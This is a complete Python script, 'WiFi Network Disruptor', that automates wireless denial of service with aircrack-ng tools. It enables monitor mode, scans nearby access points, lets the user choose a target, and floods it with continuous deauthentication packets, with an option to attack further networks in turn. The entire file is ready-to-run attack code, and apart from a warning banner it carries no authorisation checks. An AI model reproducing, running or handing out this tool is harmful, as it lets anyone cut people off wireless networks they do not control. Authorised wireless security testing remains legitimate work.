#!/usr/bin/env python3
"""
WiFi Network Disruptor
Automated WiFi scanning and deauth tool
For authorized penetration testing only
"""

import subprocess
import os
import sys
import time
import re
import threading
import signal
from datetime import datetime

class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    WHITE = '\033[97m'
    END = '\033[0m'
    BOLD = '\033[1m'

# Global flag for stopping deauth attack
stop_attack = False

def signal_handler(sig, frame):
    global stop_attack
    stop_attack = True

signal.signal(signal.SIGINT, signal_handler)

def print_banner():
    banner = f"""
{Colors.CYAN}{Colors.BOLD}
╔═══════════════════════════════════════════════════════╗
║         WiFi Network Disruptor v2.0                   ║
║         Automated Scan & Deauth Tool                  ║
╚═══════════════════════════════════════════════════════╝
{Colors.END}
{Colors.RED}{Colors.BOLD}⚠️  WARNING: For Authorized Testing Only ⚠️{Colors.END}
{Colors.YELLOW}Unauthorized use is illegal and punishable by law{Colors.END}
"""
    print(banner)

def check_root():
    if os.geteuid() != 0:
        print(f"{Colors.RED}[!] This script requires root privileges{Colors.END}")
        print(f"{Colors.YELLOW}[*] Please run with: sudo python3 {sys.argv[0]}{Colors.END}")
        sys.exit(1)

def check_dependencies():
    tools = ['airmon-ng', 'airodump-ng', 'aireplay-ng']
    missing = []
    
    for tool in tools:
        if subprocess.call(['which', tool], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL) != 0:
            missing.append(tool)
    
    if missing:
        print(f"{Colors.RED}[!] Missing required tools: {', '.join(missing)}{Colors.END}")
        print(f"{Colors.YELLOW}[*] Install with: sudo apt install aircrack-ng{Colors.END}")
        sys.exit(1)

def run_command(cmd, shell=True):
    try:
        result = subprocess.run(cmd, shell=shell, capture_output=True, text=True)
        return result.stdout
    except Exception as e:
        print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        return ""

def get_interfaces():
    print(f"\n{Colors.CYAN}[*] Detecting wireless interfaces...{Colors.END}")
    output = run_command("iwconfig 2>&1")
    
    interfaces = []
    for line in output.split('\n'):
        if 'IEEE 802.11' in line or 'ESSID' in line:
            iface = line.split()[0]
            if iface not in interfaces:
                interfaces.append(iface)
    
    return interfaces

def display_and_select_interface():
    interfaces = get_interfaces()
    
    if not interfaces:
        print(f"{Colors.RED}[!] No wireless interfaces found{Colors.END}")
        sys.exit(1)
    
    print(f"\n{Colors.GREEN}{Colors.BOLD}Available Wireless Interfaces:{Colors.END}")
    for i, iface in enumerate(interfaces, 1):
        print(f"{Colors.CYAN}[{i}]{Colors.END} {iface}")
    
    while True:
        try:
            choice = input(f"\n{Colors.YELLOW}Select interface [1-{len(interfaces)}]: {Colors.END}")
            idx = int(choice) - 1
            if 0 <= idx < len(interfaces):
                return interfaces[idx]
            print(f"{Colors.RED}[!] Invalid selection{Colors.END}")
        except (ValueError, KeyboardInterrupt):
            print(f"\n{Colors.RED}[!] Invalid input{Colors.END}")

def enable_monitor_mode(interface):
    print(f"\n{Colors.CYAN}[*] Enabling monitor mode on {interface}...{Colors.END}")
    
    # Kill interfering processes
    print(f"{Colors.YELLOW}[*] Killing interfering processes...{Colors.END}")
    subprocess.run("airmon-ng check kill", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    # Enable monitor mode
    subprocess.run(f"airmon-ng start {interface}", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    time.sleep(2)
    
    # Find monitor interface
    interfaces = get_interfaces()
    monitor_iface = None
    
    for iface in interfaces:
        if 'mon' in iface.lower():
            monitor_iface = iface
            break
    
    if monitor_iface:
        print(f"{Colors.GREEN}[✓] Monitor mode enabled: {monitor_iface}{Colors.END}")
        return monitor_iface
    else:
        print(f"{Colors.RED}[!] Failed to enable monitor mode{Colors.END}")
        sys.exit(1)

def parse_airodump_output(output):
    """Parse airodump-ng output to extract network information"""
    networks = []
    lines = output.split('\n')
    
    in_ap_section = False
    for line in lines:
        if 'BSSID' in line and 'PWR' in line:
            in_ap_section = True
            continue
        
        if in_ap_section and line.strip():
            # Check if this line contains a network (has MAC address format)
            if re.search(r'([0-9A-Fa-f]{2}[:-]){5}([0-9A-Fa-f]{2})', line):
                parts = line.split()
                if len(parts) >= 13:
                    bssid = parts[0]
                    pwr = parts[1]
                    channel = parts[3]
                    essid = ' '.join(parts[13:]) if len(parts) > 13 else '<Hidden>'
                    
                    # Only add if we have valid data
                    if bssid and channel.isdigit():
                        networks.append({
                            'bssid': bssid,
                            'pwr': pwr,
                            'channel': channel,
                            'essid': essid.strip()
                        })
    
    return networks

def scan_networks(interface, scan_time=10):
    print(f"\n{Colors.CYAN}[*] Scanning for networks on {interface}...{Colors.END}")
    print(f"{Colors.YELLOW}[*] Scanning for {scan_time} seconds...{Colors.END}\n")
    
    output_file = f"/tmp/scan_{int(time.time())}"
    
    # Start airodump-ng in background
    proc = subprocess.Popen(
        f"airodump-ng {interface} --write {output_file} --output-format csv",
        shell=True,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )
    
    # Scan for specified time
    for i in range(scan_time):
        print(f"\r{Colors.CYAN}[*] Scanning... {scan_time - i} seconds remaining{Colors.END}", end='', flush=True)
        time.sleep(1)
    
    # Stop the scan
    proc.terminate()
    proc.wait()
    print(f"\n{Colors.GREEN}[✓] Scan complete{Colors.END}\n")
    
    # Read and parse the CSV file
    csv_file = output_file + "-01.csv"
    networks = []
    
    if os.path.exists(csv_file):
        try:
            with open(csv_file, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()
                
            # Parse CSV manually
            lines = content.split('\n')
            ap_section = False
            
            for line in lines:
                if 'BSSID' in line and 'First time seen' in line:
                    ap_section = True
                    continue
                
                if ap_section and line.strip() and not line.startswith('Station MAC'):
                    parts = [p.strip() for p in line.split(',')]
                    if len(parts) >= 14 and re.match(r'([0-9A-Fa-f]{2}[:]){5}[0-9A-Fa-f]{2}', parts[0]):
                        bssid = parts[0]
                        channel = parts[3]
                        pwr = parts[8]
                        essid = parts[13] if parts[13] else '<Hidden>'
                        
                        # Validate channel is numeric
                        if channel and channel.strip() and channel.strip().replace('-','').isdigit():
                            networks.append({
                                'bssid': bssid,
                                'channel': channel.strip().replace('-', ''),
                                'pwr': pwr if pwr else '-1',
                                'essid': essid if essid else '<Hidden>'
                            })
        except Exception as e:
            print(f"{Colors.RED}[!] Error parsing scan results: {e}{Colors.END}")
    
    # Clean up
    for ext in ['csv', 'cap', 'kismet.csv', 'kismet.netxml', 'log.csv']:
        try:
            os.remove(f"{output_file}-01.{ext}")
        except:
            pass
    
    return networks

def display_networks(networks):
    if not networks:
        print(f"{Colors.RED}[!] No networks found{Colors.END}")
        return
    
    print(f"{Colors.GREEN}{Colors.BOLD}{'='*80}{Colors.END}")
    print(f"{Colors.GREEN}{Colors.BOLD}{'ID':<4} {'BSSID':<20} {'CH':<4} {'PWR':<6} {'ESSID':<30}{Colors.END}")
    print(f"{Colors.GREEN}{Colors.BOLD}{'='*80}{Colors.END}")
    
    for i, network in enumerate(networks, 1):
        essid = network['essid'][:28] + '..' if len(network['essid']) > 28 else network['essid']
        
        # Safe power level parsing
        try:
            pwr_val = int(network['pwr'])
            pwr_color = Colors.GREEN if pwr_val > -60 else Colors.YELLOW if pwr_val > -75 else Colors.RED
        except (ValueError, TypeError):
            pwr_color = Colors.WHITE
        
        print(f"{Colors.CYAN}{i:<4}{Colors.END} "
              f"{Colors.BLUE}{network['bssid']:<20}{Colors.END} "
              f"{Colors.YELLOW}{network['channel']:<4}{Colors.END} "
              f"{pwr_color}{network['pwr']:<6}{Colors.END} "
              f"{Colors.WHITE}{essid:<30}{Colors.END}")
    
    print(f"{Colors.GREEN}{Colors.BOLD}{'='*80}{Colors.END}\n")

def select_target(networks):
    while True:
        try:
            choice = input(f"{Colors.YELLOW}Enter target network ID (or 'r' to rescan, 'q' to quit): {Colors.END}")
            
            if choice.lower() == 'q':
                return None
            
            if choice.lower() == 'r':
                return 'rescan'
            
            idx = int(choice) - 1
            if 0 <= idx < len(networks):
                return networks[idx]
            
            print(f"{Colors.RED}[!] Invalid ID. Please select 1-{len(networks)}{Colors.END}")
        except ValueError:
            print(f"{Colors.RED}[!] Invalid input{Colors.END}")
        except KeyboardInterrupt:
            return None

def deauth_attack_continuous(interface, target):
    global stop_attack
    
    bssid = target['bssid']
    channel = target['channel']
    essid = target['essid']
    
    print(f"\n{Colors.RED}{Colors.BOLD}{'='*80}{Colors.END}")
    print(f"{Colors.RED}{Colors.BOLD}STARTING DEAUTHENTICATION ATTACK{Colors.END}")
    print(f"{Colors.RED}{Colors.BOLD}{'='*80}{Colors.END}")
    print(f"{Colors.YELLOW}Target BSSID:   {Colors.CYAN}{bssid}{Colors.END}")
    print(f"{Colors.YELLOW}Target ESSID:   {Colors.CYAN}{essid}{Colors.END}")
    print(f"{Colors.YELLOW}Channel:        {Colors.CYAN}{channel}{Colors.END}")
    print(f"{Colors.RED}{Colors.BOLD}{'='*80}{Colors.END}")
    print(f"{Colors.RED}[*] Press Ctrl+C to STOP the attack{Colors.END}\n")
    
    time.sleep(2)
    
    packet_count = 0
    start_time = time.time()
    
    try:
        while not stop_attack:
            # Send deauth packets (0 = continuous)
            cmd = f"aireplay-ng --deauth 0 -a {bssid} {interface}"
            proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            
            # Monitor output
            while not stop_attack:
                try:
                    if proc.poll() is not None:
                        break
                    time.sleep(0.1)
                    packet_count += 64  # Approximate packets per iteration
                    elapsed = int(time.time() - start_time)
                    
                    # Update status
                    print(f"\r{Colors.RED}[*] Packets sent: {packet_count:,} | Elapsed: {elapsed}s | Rate: {packet_count//max(elapsed,1)}/s{Colors.END}", end='', flush=True)
                    
                except KeyboardInterrupt:
                    stop_attack = True
                    break
            
            if proc.poll() is None:
                proc.terminate()
                proc.wait()
            
            if stop_attack:
                break
                
    except KeyboardInterrupt:
        pass
    finally:
        print(f"\n\n{Colors.GREEN}{'='*80}{Colors.END}")
        print(f"{Colors.GREEN}[✓] Attack stopped{Colors.END}")
        print(f"{Colors.CYAN}[*] Total packets sent: {packet_count:,}{Colors.END}")
        print(f"{Colors.CYAN}[*] Total time: {int(time.time() - start_time)} seconds{Colors.END}")
        print(f"{Colors.GREEN}{'='*80}{Colors.END}\n")

def cleanup_monitor_mode(interface):
    print(f"\n{Colors.CYAN}[*] Cleaning up...{Colors.END}")
    subprocess.run(f"airmon-ng stop {interface}", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run("service NetworkManager restart", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    print(f"{Colors.GREEN}[✓] Monitor mode disabled{Colors.END}")

def main():
    global stop_attack
    
    try:
        print_banner()
        check_root()
        check_dependencies()
        
        # Step 1: Select interface
        interface = display_and_select_interface()
        
        # Step 2: Enable monitor mode
        monitor_iface = enable_monitor_mode(interface)
        
        while True:
            stop_attack = False
            
            # Step 3: Scan for networks
            networks = scan_networks(monitor_iface, scan_time=10)
            
            # Step 4: Display networks
            display_networks(networks)
            
            if not networks:
                print(f"{Colors.RED}[!] No networks found. Exiting...{Colors.END}")
                break
            
            # Step 5: Select target
            target = select_target(networks)
            
            if target is None:
                break
            
            if target == 'rescan':
                continue
            
            # Step 6: Launch attack
            deauth_attack_continuous(monitor_iface, target)
            
            # Ask if user wants to continue
            choice = input(f"\n{Colors.YELLOW}Attack another network? (y/n): {Colors.END}")
            if choice.lower() != 'y':
                break
        
        # Cleanup
        cleanup_monitor_mode(monitor_iface)
        print(f"\n{Colors.CYAN}[*] Exiting...{Colors.END}")
        
    except KeyboardInterrupt:
        print(f"\n\n{Colors.CYAN}[*] Interrupted by user{Colors.END}")
        if 'monitor_iface' in locals():
            cleanup_monitor_mode(monitor_iface)
    except Exception as e:
        print(f"\n{Colors.RED}[!] Error: {e}{Colors.END}")
        if 'monitor_iface' in locals():
            cleanup_monitor_mode(monitor_iface)
        sys.exit(1)

if __name__ == "__main__":
    main()
